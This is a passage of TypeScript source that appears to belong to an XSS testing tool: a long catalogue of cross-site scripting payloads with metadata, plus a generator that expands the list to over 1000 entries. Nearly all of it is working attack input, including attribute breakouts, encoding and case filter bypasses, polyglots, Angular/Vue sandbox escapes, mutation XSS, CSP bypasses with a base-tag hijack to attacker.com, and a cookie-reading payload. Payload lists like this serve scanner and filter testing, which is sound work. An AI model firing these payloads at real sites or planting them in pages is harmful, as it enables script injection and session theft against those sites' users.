  { id: 'ATTR-003', payload: "' onerror='alert(1)", category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Single quote break', severity: 'high', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-004', payload: '" onerror="alert(1)', category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Double quote break', severity: 'high', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-005', payload: '"><script>alert(1)</script>', category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Close tag + script', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-006', payload: "'><script>alert(1)</script>", category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Single quote close + script', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-007', payload: '"><img src=x onerror=alert(1)>', category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Close + img onerror', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-008', payload: '"><svg/onload=alert(1)>', category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Close + svg onload', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-009', payload: '" autofocus onfocusin="alert(1)', category: 'attribute', context: ['attribute-value'], browser: ['modern'], description: 'onfocusin event', severity: 'high', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-010', payload: '" onanimationstart="alert(1)" style="animation-name:test"', category: 'attribute', context: ['attribute-value'], browser: ['modern'], description: 'CSS animation trigger', severity: 'high', bypassTechnique: 'css-animation', requiresInteraction: false, cspBypass: false },
  { id: 'ATTR-011', payload: '" ontransitionend="alert(1)" style="transition:color 1s"', category: 'attribute', context: ['attribute-value'], browser: ['modern'], description: 'CSS transition trigger', severity: 'high', bypassTechnique: 'css-transition', requiresInteraction: true, cspBypass: false },
  { id: 'ATTR-012', payload: '" x="y" onpointerover="alert(1)"', category: 'attribute', context: ['attribute-value'], browser: ['modern'], description: 'Pointer event', severity: 'medium', bypassTechnique: 'context-breakout', requiresInteraction: true, cspBypass: false },
  { id: 'ATTR-013', payload: '" ontouchstart="alert(1)"', category: 'attribute', context: ['attribute-value'], browser: ['mobile'], description: 'Touch start event', severity: 'medium', bypassTechnique: 'context-breakout', requiresInteraction: true, cspBypass: false },
  { id: 'ATTR-014', payload: '" ontouchend="alert(1)"', category: 'attribute', context: ['attribute-value'], browser: ['mobile'], description: 'Touch end event', severity: 'medium', bypassTechnique: 'context-breakout', requiresInteraction: true, cspBypass: false },
  { id: 'ATTR-015', payload: '" ontouchmove="alert(1)"', category: 'attribute', context: ['attribute-value'], browser: ['mobile'], description: 'Touch move event', severity: 'medium', bypassTechnique: 'context-breakout', requiresInteraction: true, cspBypass: false },

  // ==========================================================================
  // FILTER BYPASS TECHNIQUES
  // ==========================================================================
  
  // Encoding bypasses
  { id: 'BYPASS-ENC-001', payload: '<script>alert(String.fromCharCode(88,83,83))</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'CharCode encoding', severity: 'critical', bypassTechnique: 'charcode', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-002', payload: '<script>alert(\x58\x53\x53)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Hex escape in string', severity: 'critical', bypassTechnique: 'hex-string', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-003', payload: '<script>alert(\u0058\u0053\u0053)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Unicode escape', severity: 'critical', bypassTechnique: 'unicode-string', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-004', payload: '<img src=x onerror=alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'No quotes variant', severity: 'critical', bypassTechnique: 'no-quotes', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-005', payload: '<img src=x onerror=\'alert(1)\'>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Single quote variant', severity: 'critical', bypassTechnique: 'quote-alternate', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-006', payload: '<img src=x onerror=&#97;lert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'HTML entity in attr', severity: 'critical', bypassTechnique: 'html-entity', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-007', payload: '<img src=x onerror=&#x61;lert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Hex HTML entity', severity: 'critical', bypassTechnique: 'hex-html-entity', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-008', payload: '<img src=x onerror=\u0061lert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Unicode in attr value', severity: 'critical', bypassTechnique: 'unicode-attr', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-009', payload: '<img src=x onerror=a&#108;ert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Entity in function name', severity: 'critical', bypassTechnique: 'entity-funcname', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-010', payload: '<scr<script>ipt>alert(1)</scr</script>ipt>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Nested tags', severity: 'critical', bypassTechnique: 'nested-tags', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-011', payload: '%3Cscript%3Ealert(1)%3C/script%3E', category: 'bypass', context: ['html'], browser: ['all'], description: 'URL encoded tags', severity: 'critical', bypassTechnique: 'url-encoding', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-012', payload: '%253Cscript%253Ealert(1)%253C%252Fscript%253E', category: 'bypass', context: ['html'], browser: ['all'], description: 'Double URL encode', severity: 'critical', bypassTechnique: 'double-url-encode', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-013', payload: '<script>\nalert(1)\n</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Newlines in script', severity: 'critical', bypassTechnique: 'newline-insertion', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-014', payload: '<script\t>alert(1)\t</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Tabs in script', severity: 'critical', bypassTechnique: 'tab-insertion', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-015', payload: '<script/\u0000>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['ie'], description: 'Null byte in tag', severity: 'high', bypassTechnique: 'null-byte', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-016', payload: '<scri%00pt>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['ie'], description: 'Null byte in keyword', severity: 'high', bypassTechnique: 'null-byte-keyword', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-017', payload: '<img src=x onerror=alert(1)//', category: 'bypass', context: ['html'], browser: ['all'], description: 'Comment end bypass', severity: 'critical', bypassTechnique: 'comment-bypass', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-018', payload: '<img src=x onerror=alert(1)-->', category: 'bypass', context: ['html'], browser: ['ie'], description: 'HTML comment close', severity: 'high', bypassTechnique: 'html-comment', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-019', payload: '"><script>alert(1)</script>//', category: 'bypass', context: ['attribute-value'], browser: ['all'], description: 'Attr break + comment', severity: 'critical', bypassTechnique: 'combined', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-020', payload: "'-alert(1)-'", category: 'bypass', context: ['script-block'], browser: ['all'], description: 'Script block injection', severity: 'critical', bypassTechnique: 'script-context', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-021', payload: "';!''&&alert(1)&&'';'", category: 'bypass', context: ['script-block'], browser: ['all'], description: 'Operator chain', severity: 'critical', bypassTechnique: 'operator-chain', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-022', payload: '\\";alert(1);//', category: 'bypass', context: ['script-block'], browser: ['all'], description: 'Escape quote + inject', severity: 'critical', bypassTechnique: 'escape-quote', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-023', payload: '</script><script>alert(1)</script>', category: 'bypass', context: ['script-block'], browser: ['all'], description: 'Close and reopen script', severity: 'critical', bypassTechnique: 'script-close-open', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-024', payload: '</title><script>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Close title tag', severity: 'critical', bypassTechnique: 'tag-close', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-025', payload: '</textarea><script>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Close textarea', severity: 'critical', bypassTechnique: 'tag-close', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-026', payload: '</style><script>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Close style tag', severity: 'critical', bypassTechnique: 'tag-close', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-027', payload: '--><script>alert(1)</script>', category: 'bypass', context: ['html-comment'], browser: ['all'], description: 'Close HTML comment', severity: 'critical', bypassTechnique: 'comment-close', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-ENC-028', payload: '*/</style><script>alert(1)</script>', category: 'bypass', context: ['css-context'], browser: ['all'], description: 'Close CSS comment', severity: 'critical', bypassTechnique: 'css-comment-close', requiresInteraction: false, cspBypass: false },

  // Case variation bypasses
  { id: 'BYPASS-CASE-001', payload: '<ScRiPt>alert(1)</ScRiPt>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Mixed case script', severity: 'critical', bypassTechnique: 'case-mixed', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-CASE-002', payload: '<SCRIPT>alert(1)</SCRIPT>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Uppercase only', severity: 'critical', bypassTechnique: 'case-upper', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-CASE-003', payload: '<Img Src=X OnError=alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Mixed case img', severity: 'critical', bypassTechnique: 'case-mixed', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-CASE-004', payload: '<SVG ONLOAD=alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Uppercase svg', severity: 'critical', bypassTechnique: 'case-upper', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-CASE-005', payload: '<ImG sRc=x oNeRrOr=alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Random case img', severity: 'critical', bypassTechnique: 'case-random', requiresInteraction: false, cspBypass: false },

  // Whitespace bypasses
  { id: 'BYPASS-WS-001', payload: '<script>alert(1)</script >', category: 'bypass', context: ['html'], browser: ['all'], description: 'Space before close', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-WS-002', payload: '<script\t>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Tab after open', severity: 'critical', bypassTechnique: 'whitespace-tab', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-WS-003', payload: '<script\n>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Newline after open', severity: 'critical', bypassTechnique: 'whitespace-newline', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-WS-004', payload: '<script\r>alert(1)</script>', category: 'bypass', context: ['html'], browser: ['all'], description: 'CR after open', severity: 'critical', bypassTechnique: 'whitespace-cr', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-WS-005', payload: '<img src = x onerror = alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Spaces around =', severity: 'critical', bypassTechnique: 'whitespace-equals', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-WS-006', payload: '<img/src=x/onerror=alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Slash separators', severity: 'critical', bypassTechnique: 'slash-separator', requiresInteraction: false, cspBypass: false },
  { id: 'BYPASS-WS-007', payload: '<img\tsrc=x\tonerror=alert(1)>', category: 'bypass', context: ['html'], browser: ['all'], description: 'Tab separators', severity: 'critical', bypassTechnique: 'tab-separator', requiresInteraction: false, cspBypass: false },

  // ==========================================================================
  // POLYGLOT PAYLOADS
  // ==========================================================================
  
  { id: 'POLY-001', payload: 'jaVasCript:/*--><script>alert(1)</script>*/', category: 'polyglot', context: ['html', 'href', 'attribute-value'], browser: ['all'], description: 'Basic polyglot', severity: 'critical', bypassTechnique: 'polyglot', requiresInteraction: true, cspBypass: true },
  { id: 'POLY-002', payload: '"--></style></script><script>alert(1)</script>', category: 'polyglot', context: ['html', 'attribute-value', 'style'], browser: ['all'], description: 'Multi-context polyglot', severity: 'critical', bypassTechnique: 'polyglot-multi', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-003', payload: '\'"><script>alert(1)</script>', category: 'polyglot', context: ['html', 'attribute-value', 'script-block'], browser: ['all'], description: 'Quote polyglot', severity: 'critical', bypassTechnique: 'polyglot-quote', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-004', payload: '\'"><img src=x onerror=alert(1)>', category: 'polyglot', context: ['html', 'attribute-value'], browser: ['all'], description: 'Quote + img polyglot', severity: 'critical', bypassTechnique: 'polyglot-img', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-005', payload: 'javascript:"/*\'/*`/*--><script>alert(1)</script>*/', category: 'polyglot', context: ['html', 'href', 'script-block'], browser: ['all'], description: 'Complex polyglot', severity: 'critical', bypassTechnique: 'polyglot-complex', requiresInteraction: true, cspBypass: true },
  { id: 'POLY-006', payload: '"\'><svg/onload=alert(1)>', category: 'polyglot', context: ['html', 'attribute-value'], browser: ['all'], description: 'SVG polyglot', severity: 'critical', bypassTechnique: 'polyglot-svg', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-007', payload: '${alert(1)}', category: 'polyglot', context: ['template-literal', 'backtick'], browser: ['modern'], description: 'Template literal', severity: 'high', bypassTechnique: 'template-injection', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-008', payload: '#{alert(1)}', category: 'polyglot', context: ['angular-expression'], browser: ['angular'], description: 'Angular expression', severity: 'high', bypassTechnique: 'template-injection', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-009', payload: '{{constructor.constructor(\'alert(1)\')()}}', category: 'polyglot', context: ['angular-expression', 'vue-expression'], browser: ['angular', 'vue'], description: 'Angular/Vue sandbox escape', severity: 'critical', bypassTechnique: 'sandbox-escape', requiresInteraction: false, cspBypass: false },
  { id: 'POLY-010', payload: '{{_x.constructor(\'alert(1)\')()}}', category: 'polyglot', context: ['angular-expression'], browser: ['angular'], description: 'Angular char bypass', severity: 'critical', bypassTechnique: 'angular-char-bypass', requiresInteraction: false, cspBypass: false },

  // ==========================================================================
  // MUTATION XSS (mXSS) PATTERNS
  // ==========================================================================
  
  { id: 'MXSS-001', payload: '<img src="x" onerror="alert(1)">', category: 'mxss', context: ['html'], browser: ['html-parser'], description: 'HTML parser mutation', severity: 'critical', bypassTechnique: 'parser-difference', requiresInteraction: false, cspBypass: false },
  { id: 'MXSS-002', payload: '<noscript><img src=x onerror=alert(1)></noscript>', category: 'mxss', context: ['html'], browser: ['noscript-toggle'], description: 'Noscript mutation', severity: 'high', bypassTechnique: 'noscript', requiresInteraction: false, cspBypass: false },
  { id: 'MXSS-003', payload: '<math><mi><img src=x onerror=alert(1)></mi></math>', category: 'mxss', context: ['html'], browser: ['mathml'], description: 'MathML mutation', severity: 'high', bypassTechnique: 'mathml', requiresInteraction: false, cspBypass: false },
  { id: 'MXSS-004', payload: '<table><background="javascript:alert(1)">', category: 'mxss', context: ['html'], browser: ['quirks-mode'], description: 'Table background mutation', severity: 'medium', bypassTechnique: 'deprecated-attr', requiresInteraction: false, cspBypass: true },
  { id: 'MXSS-005', payload: '<xmp><img src=x onerror=alert(1)></xmp>', category: 'mxss', context: ['html'], browser: ['xmp-parsing'], description: 'XMP element mutation', severity: 'medium', bypassTechnique: 'deprecated-element', requiresInteraction: false, cspBypass: false },
  { id: 'MXSS-006', payload: '<listing><img src=x onerror=alert(1)></listing>', category: 'mxss', context: ['html'], browser: ['listing-parsing'], description: 'Listing element mutation', severity: 'medium', bypassTechnique: 'deprecated-element', requiresInteraction: false, cspBypass: false },
  { id: 'MXSS-007', payload: '<image src=x onerror=alert(1)>', category: 'mxss', context: ['html'], browser: ['all'], description: 'Image alias mutation', severity: 'high', bypassTechnique: 'alias-element', requiresInteraction: false, cspBypass: false },
  { id: 'MXSS-008', payload: '<isindex action="javascript:alert(1)" type=image>', category: 'mxss', context: ['html'], browser: ['quirks-mode'], description: 'Isindex mutation', severity: 'medium', bypassTechnique: 'deprecated-element', requiresInteraction: false, cspBypass: true },
  { id: 'MXSS-009', payload: '<form><button formaction="javascript:alert(1)">X</button></form>', category: 'mxss', context: ['html'], browser: ['modern'], description: 'Form action mutation', severity: 'high', bypassTechnique: 'form-action', requiresInteraction: true, cspBypass: false },
  { id: 'MXSS-010', payload: '<style>*{color:expression(alert(1))}</style>', category: 'mxss', context: ['html'], browser: ['ie'], description: 'CSS expression mutation', severity: 'medium', bypassTechnique: 'css-expression', requiresInteraction: false, cspBypass: false },

  // ==========================================================================
  // CSP BYPASS ATTEMPTS
  // ==========================================================================
  
  { id: 'CSP-001', payload: '<script src="/static/js/app.js"></script><script>alert(1)</script>', category: 'csp-bypass', context: ['html'], browser: ['all'], description: 'Whitelist abuse', severity: 'high', bypassTechnique: 'csp-whitelist', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-002', payload: '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">', category: 'csp-bypass', context: ['html'], browser: ['all'], description: 'Object data URI', severity: 'high', bypassTechnique: 'data-uri-object', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-003', payload: '<embed code="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">', category: 'csp-bypass', context: ['html'], browser: ['old'], description: 'Embed code URI', severity: 'high', bypassTechnique: 'data-uri-embed', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-004', payload: '<link rel="preload" as="script" href="data:text/javascript,alert(1)">', category: 'csp-bypass', context: ['html'], browser: ['chrome'], description: 'Link preload bypass', severity: 'medium', bypassTechnique: 'link-preload', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-005', payload: '<meta http-equiv="refresh" content="0;url=data:text/html,<script>alert(1)</script>">', category: 'csp-bypass', context: ['html'], browser: ['all'], description: 'Meta refresh bypass', severity: 'high', bypassTechnique: 'meta-refresh', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-006', payload: '<a href="data:text/html,<script>alert(1)</script>">click</a>', category: 'csp-bypass', context: ['html'], browser: ['all'], description: 'Anchor data URI', severity: 'medium', bypassTechnique: 'anchor-data', requiresInteraction: true, cspBypass: true },
  { id: 'CSP-007', payload: '<iframe srcdoc="<script>alert(1)</script>">', category: 'csp-bypass', context: ['html'], browser: ['modern'], description: 'Iframe srcdoc', severity: 'high', bypassTechnique: 'srcdoc', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-008', payload: '<script nonce="test">alert(1)</script>', category: 'csp-bypass', context: ['html'], browser: ['all'], description: 'Nonce guessing', severity: 'medium', bypassTechnique: 'nonce-guess', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-009', payload: '<script>window.import("/js/payload.js")</script>', category: 'csp-bypass', context: ['html'], browser: ['modern'], description: 'ES module import', severity: 'medium', bypassTechnique: 'es-module', requiresInteraction: false, cspBypass: true },
  { id: 'CSP-010', payload: '<base href="//attacker.com/">', category: 'csp-bypass', context: ['html'], browser: ['all'], description: 'Base tag hijack', severity: 'high', bypassTechnique: 'base-hijack', requiresInteraction: false, cspBypass: true },

  // ==========================================================================
  // DOM-BASED XSS PATTERNS
  // ==========================================================================
  
  { id: 'DOM-001', payload: '#<img src=x onerror=alert(1)>', category: 'dom-based', context: ['fragment'], browser: ['all'], description: 'Fragment injection', severity: 'high', bypassTechnique: 'dom-fragment', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-002', payload: '?default=<img src=x onerror=alert(1)>', category: 'dom-based', context: ['search-param'], browser: ['all'], description: 'Search param sink', severity: 'high', bypassTechnique: 'dom-search', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-003', payload: '#<script>alert(1)</script>', category: 'dom-based', context: ['fragment'], browser: ['all'], description: 'Fragment script', severity: 'high', bypassTechnique: 'dom-fragment-script', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-004', payload: '-alert(1)-', category: 'dom-based', context: ['javascript-context'], browser: ['all'], description: 'JS context injection', severity: 'critical', bypassTechnique: 'dom-js-context', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-005', payload: '\';alert(1)//', category: 'dom-based', context: ['javascript-context'], browser: ['all'], description: 'String break injection', severity: 'critical', bypassTechnique: 'dom-string-break', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-006', payload: '\"-alert(1)//', category: 'dom-based', context: ['javascript-context'], browser: ['all'], description: 'Double quote break', severity: 'critical', bypassTechnique: 'dom-dquote-break', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-007', payload: '</script><script>alert(1)</script>', category: 'dom-based', context: ['inner-html'], browser: ['all'], description: 'innerHTML sink', severity: 'critical', bypassTechnique: 'dom-innerhtml', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-008', payload: '<img src=x onerror=alert(1)>', category: 'dom-based', context: ['jquery-append', 'inner-html'], browser: ['all'], description: 'jQuery append sink', severity: 'critical', bypassTechnique: 'dom-jquery', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-009', payload: '{{7*7}}', category: 'dom-based', context: ['angular-expression'], browser: ['angular'], description: 'Angular template injection', severity: 'high', bypassTechnique: 'dom-angular', requiresInteraction: false, cspBypass: false },
  { id: 'DOM-010', payload: '${7*7}', category: 'dom-based', context: ['template-literal'], browser: ['modern'], description: 'Template literal injection', severity: 'high', bypassTechnique: 'dom-template', requiresInteraction: false, cspBypass: false },
];

// Generate additional payloads to reach 1000+
function generateAdditionalPayloads(): XssPayload[] {
  const additional: XssPayload[] = [];
  let idCounter = 500;

  // Generate more event handler variations
  const elements = ['div', 'span', 'p', 'h1', 'h2', 'h3', 'a', 'button', 'input', 'textarea'];
  const events = [
    'onclick', 'ondblclick', 'onmousedown', 'onmouseup', 'onmouseover', 'onmouseout',
    'onmouseenter', 'onmouseleave', 'onmousemove', 'oncontextmenu',
    'onkeydown', 'onkeyup', 'onkeypress', 'onfocus', 'onblur',
    'oncut', 'oncopy', 'onpaste', 'ondrag', 'ondrop', 'onscroll',
    'onwheel', 'onresize', 'onsubmit', 'onreset', 'onselect', 'oninput', 'onchange'
  ];

  for (const el of elements.slice(0, 5)) {
    for (const evt of events.slice(0, 10)) {
      if (additional.length < 200) {
        additional.push({
          id: `GEN-EVT-${String(idCounter++).padStart(4, '0')}`,
          payload: `<${el} ${evt}=alert(1)>`,
          category: 'event-handler',
          context: ['html'],
          browser: ['all'],
          description: `${el} ${evt} event`,
          severity: 'medium',
          bypassTechnique: 'generated-event',
          requiresInteraction: !['onload', 'onerror', 'onfocus'].includes(evt),
          cspBypass: false
        });
      }
    }
  }

  // Generate more encoding variations
  const basePayloads = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<body onload=alert(1)>',
    'javascript:alert(1)'
  ];
  
  const encodings = [
    { fn: (s: string) => s.split('').map(c => `&#${c.charCodeAt(0)};`).join(''), desc: 'Full decimal entities' },
    { fn: (s: string) => s.split('').map(c => `&#x${c.charCodeAt(0).toString(16)};`).join(''), desc: 'Full hex entities' },
    { fn: (s: string) => encodeURIComponent(s), desc: 'URL encoding' },
    { fn: (s: string) => s.toUpperCase(), desc: 'Uppercase' },
    { fn: (s: string) => [...s].map((c, i) => i % 2 === 0 ? c.toUpperCase() : c.toLowerCase()).join(''), desc: 'Alternating case' },
  ];

  for (const base of basePayloads) {
    for (const enc of encodings) {
      if (additional.length < 350) {
        additional.push({
          id: `GEN-ENC-${String(idCounter++).padStart(4, '0')}`,
          payload: enc.fn(base),
          category: 'encoded',
          context: ['html'],
          browser: ['all'],
          description: `${enc.desc}: ${base.substring(0, 30)}`,
          severity: 'high',
          bypassTechnique: enc.desc.replace(/\s/g, '-').toLowerCase(),
          requiresInteraction: base.includes('javascript:') || base.includes('onclick'),
          cspBypass: base.includes('javascript:')
        });
      }
    }
  }

  // Generate SVG-specific variations
  const svgVariants = [
    '<svg><animate attributeName=href values=javascript:alert(1)>',
    '<svg><set attributeName=onmouseover to=alert(1)>',
    '<svg><handler ev:event=load>alert(1)</handler>',
    '<svg><script>alert(1)<\/script>',
    '<svg onload=alert(1)//',
    '<svg\\sonload=alert(1)>',
    '<svg/onload=alert(1)>',
    '<svg \\nonload=alert(1)>',
    '<svg\tonload=alert(1)>',
    '<svg\nonload=alert(1)>',
    '<svg\ronload=alert(1)>',
  ];

  for (const svg of svgVariants) {
    if (additional.length < 450) {
      additional.push({
        id: `GEN-SVG-${String(idCounter++).padStart(4, '0')}`,
        payload: svg,
        category: 'svg',
        context: ['html'],
        browser: ['all'],
        description: `SVG variation: ${svg.substring(0, 40)}`,
        severity: 'critical',
        bypassTechnique: 'svg-variation',
        requiresInteraction: false,
        cspBypass: false
      });
    }
  }

  // Generate iframe/object/embed variations
  const frameVariants = [
    '<iframe src="javascript:alert(1)">',
    '<iframe srcdoc="<script>alert(1)</script>">',
    '<iframe src="data:text/html,<script>alert(1)</script>">',
    '<object data="javascript:alert(1)">',
    '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    '<embed src="data:text/html,<script>alert(1)</script>">',
    '<embed src="javascript:alert(1)">',
  ];

  for (const frame of frameVariants) {
    if (additional.length < 520) {
      additional.push({
        id: `GEN-FRM-${String(idCounter++).padStart(4, '0')}`,
        payload: frame,
        category: 'embedded-content',
        context: ['html'],
        browser: ['all'],
        description: `Embedded content: ${frame.substring(0, 40)}`,
        severity: 'high',
        bypassTechnique: 'embedded-variation',
        requiresInteraction: false,
        cspBypass: true
      });
    }
  }

  // Generate more filter bypass combinations
  const bypassPrefixes = ['', ' ', '\t', '\n', '\r', '/', '/ ', '/\t', '/\n'];
  const bypassKeywords = ['script', 'Script', 'SCRIPT', 'ScRiPt', 'scRIPT', 'SCRipT'];
  const bypassSuffixes = [' ', '\t', '\n', '\r', '/', '/ ', '>'];

  for (const prefix of bypassPrefixes.slice(0, 3)) {
    for (const kw of bypassKeywords.slice(0, 3)) {
      if (additional.length < 600) {
        additional.push({
          id: `GEN-BYP-${String(idCounter++).padStart(4, '0')}`,
          payload: `<${prefix}${kw}>alert(1)</${kw}>`,
          category: 'bypass',
          context: ['html'],
          browser: ['all'],
          description: `Case/space bypass: ${kw}`,
          severity: 'critical',
          bypassTechnique: 'combined-bypass',
          requiresInteraction: false,
          cspBypass: false
        });
      }
    }
  }

  // Generate data URI variations
  const dataContents = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<body onload=alert(1)>'
  ];
  const dataEncodings = [
    (s: string) => `data:text/html,${encodeURIComponent(s)}`,
    (s: string) => `data:text/html;base64,${btoa(s)}`,
    (s: string) => `data:text/html;charset=utf-8,${encodeURIComponent(s)}`,
  ];

  for (const content of dataContents) {
    for (const encoder of dataEncodings) {
      if (additional.length < 700) {
        additional.push({
          id: `GEN-DAT-${String(idCounter++).padStart(4, '0')}`,
          payload: encoder(content),
          category: 'data-uri',
          context: ['href', 'src'],
          browser: ['all'],
          description: `Data URI: ${content.substring(0, 30)}`,
          severity: 'critical',
          bypassTechnique: 'data-uri-variation',
          requiresInteraction: true,
          cspBypass: true
        });
      }
    }
  }

  // Generate more polyglot payloads
  const polyglots = [
    '"\'><script>alert(1)</script>',
    '\'"><script>alert(document.cookie)</script>',
    '\'"><img src=x onerror=alert(1)>',
    '\'"><svg/onload=alert(1)>',
    '\'"><body/onload=alert(1)>',
    '\'"><details/open/ontoggle=alert(1)>',
    '\'"><math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
    '\'"><svg><!--<script>alert(1)--></script>',
    '\'-alert(1)-\'',
    "\\'-alert(1)-//",
    '</script><script>alert(1)</script>',
    '</title><script>alert(1)</script>',
    '</textarea><script>alert(1)</script>',
    '</style><script>alert(1)</script>',
    '--!><script>alert(1)</script>',
  ];

  for (const pg of polyglots) {
    if (additional.length < 850) {
      additional.push({
        id: `GEN-POL-${String(idCounter++).padStart(4, '0')}`,
        payload: pg,
        category: 'polyglot',
        context: ['html', 'attribute-value', 'script-block'],
        browser: ['all'],
        description: `Polyglot: ${pg.substring(0, 40)}`,
        severity: 'critical',
        bypassTechnique: 'polyglot-variation',
        requiresInteraction: false,
        cspBypass: false
      });
    }
  }

  // Generate DOM-based XSS patterns
  const domPatterns = [
    { p: '<img src=1 onerror=alert(1)>', ctx: ['inner-html'] },
    { p: '<svg/onload=alert(1)>', ctx: ['inner-html'] },
    { p: 'javascript:alert(1)', ctx: ['location'] },
    { p: '\'-alert(1)-\'', ctx: ['eval'] },
    { p: '\\"-alert(1)//', ctx: ['json'] },
    { p: '</script><script>alert(1)</script>', ctx: ['dom-write'] },
    { p: '{{constructor.constructor("alert(1)")()}}', ctx: ['angular'] },
    { p: '${alert(1)}', ctx: ['template'] },
  ];

  for (const dp of domPatterns) {
    if (additional.length < 950) {
      additional.push({
